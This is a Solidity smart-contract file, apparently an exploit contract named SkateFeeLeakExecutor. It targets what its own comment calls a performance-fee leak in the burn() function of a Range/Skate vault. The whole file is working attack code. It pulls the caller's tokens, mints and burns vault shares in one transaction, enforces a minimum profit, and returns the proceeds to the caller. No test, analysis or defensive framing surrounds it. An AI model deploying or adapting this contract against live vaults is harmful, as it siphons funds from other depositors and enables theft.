// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IRangeVaultLike {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function getUnderlyingBalances() external view returns (uint256, uint256);
    function getCurrentFees() external view returns (uint256, uint256);
    function performanceFee() external view returns (uint16);
    function managingFee() external view returns (uint16);
    function paused() external view returns (bool);
    function mint(uint256 mintAmount, uint256[2] calldata maxAmounts) external returns (uint256, uint256);
    function burn(uint256 burnAmount, uint256[2] calldata minAmounts) external returns (uint256, uint256);
}

/// @notice Atomic mint+burn executor for the Range/Skate VaultLib burn() performance-fee leak.
/// @dev Pulls the exact proportional capital from msg.sender, mints shares, burns all shares in the
///      same transaction, enforces minimum profit, and returns all tokenX/tokenY to msg.sender.
///      The caller must approve this contract for tokenX and tokenY beforehand.
contract SkateFeeLeakExecutor {
    function execute(
        address vault,
        address tokenX,
        address tokenY,
        uint256 mintAmount,
        uint256 minProfitX,
        uint256 minProfitY
    ) external returns (uint256 outX, uint256 outY) {
        require(mintAmount > 0, "mintAmount=0");
        require(!IRangeVaultLike(vault).paused(), "vault paused");
        _pullCapital(vault, tokenX, tokenY, mintAmount);
        require(IERC20Like(tokenX).approve(vault, type(uint256).max), "approveX");
        require(IERC20Like(tokenY).approve(vault, type(uint256).max), "approveY");
        (outX, outY) = _mintAndBurn(vault, mintAmount, minProfitX, minProfitY);
        _sweep(tokenX, tokenY);
    }

    function _pullCapital(address vault, address tokenX, address tokenY, uint256 mintAmount) internal {
        uint256 supply = IRangeVaultLike(vault).totalSupply();
        require(supply > 0, "zero supply");
        (uint256 ux, uint256 uy) = IRangeVaultLike(vault).getUnderlyingBalances();
        require(
            IERC20Like(tokenX).transferFrom(msg.sender, address(this), (ux * mintAmount + supply - 1) / supply),
            "pullX"
        );
        require(
            IERC20Like(tokenY).transferFrom(msg.sender, address(this), (uy * mintAmount + supply - 1) / supply),
            "pullY"
        );
    }

    function _mintAndBurn(
        address vault,
        uint256 mintAmount,
        uint256 minProfitX,
        uint256 minProfitY
    ) internal returns (uint256 outX, uint256 outY) {
        (uint256 usedX, uint256 usedY) = IRangeVaultLike(vault).mint(
            mintAmount,
            [type(uint256).max, type(uint256).max]
        );
        uint256 shares = IRangeVaultLike(vault).balanceOf(address(this));
        require(shares > 0, "no shares");
        (outX, outY) = IRangeVaultLike(vault).burn(shares, [uint256(0), uint256(0)]);
        require(outX >= usedX + minProfitX, "profitX below floor");
        require(outY >= usedY + minProfitY, "profitY below floor");
    }

    function _sweep(address tokenX, address tokenY) internal {
        uint256 balX = IERC20Like(tokenX).balanceOf(address(this));
        if (balX > 0) require(IERC20Like(tokenX).transfer(msg.sender, balX), "sendX");
        uint256 balY = IERC20Like(tokenY).balanceOf(address(this));
        if (balY > 0) require(IERC20Like(tokenY).transfer(msg.sender, balY), "sendY");
    }
}
